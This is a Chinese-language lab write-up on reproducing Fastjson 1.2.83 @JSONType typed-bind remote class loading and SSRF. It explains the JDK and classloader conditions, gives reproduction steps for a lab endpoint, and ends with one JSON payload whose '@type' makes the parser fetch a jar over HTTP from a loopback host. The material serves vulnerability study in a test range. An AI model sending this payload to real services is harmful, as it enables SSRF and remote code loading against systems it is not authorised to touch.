---
id: v183-jsontype
title: Fastjson 1.2.83 @JSONType typed-bind 远程类加载 / SSRF 复现
category: FastJSON <=1.2.83 高版本利用
navLabel: 1.2.83 JSONType 类加载
navOrder: 24
learnOrder: 41
difficulty: 入门
affected: 原始场景
scenario: v183-jsontype
businessEndpoint: /api/jsontype-bound
businessField: prefs
summary: 参考 dinosn/fastjson-jsontype-rce-lab：1.2.66~1.2.83 在特定 typed-bind 场景下，checkAutoType 会先通过 defaultClassLoader 探测 class reso
source: 1.0.0
versions: 1.2.83
---

# Fastjson 1.2.83 @JSONType typed-bind 远程类加载 / SSRF 复现

## 概述
参考 dinosn/fastjson-jsontype-rce-lab：1.2.66~1.2.83 在特定 typed-bind 场景下，checkAutoType 会先通过 defaultClassLoader 探测 class resource。Spring Boot fat jar 环境的 LaunchedURLClassLoader 可处理 jar:http 形式资源；JDK8 下可继续进入远程类加载条件，JDK9+ 通常只能观察到远程 HTTP/JAR 探测行为。当前靶场使用 JSON.parseObject(body, JsonTypeBoundDto.class)、autoType OFF，并在 /api/jsontype-bound 返回 jsonTypeLabCondition 便于判断条件是否命中。

## 场景信息
- Fastjson：1.2.66~1.2.83
- 推荐环境：JDK8 + Spring Boot LaunchedURLClassLoader
- 入口：typed-bind / autoType OFF
- JDK9+：主要验证 SSRF/远程资源探测

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/jsontype-bound）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type": "jar:http:..2130706433:8000.probe!.POC",
  "x": 1
}
```

## 说明
本篇由 1.0.0 原项目场景「Fastjson 1.2.83 @JSONType typed-bind 远程类加载 / SSRF 复现」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v183-jsontype`
- 默认端点：`/api/jsontype-bound`
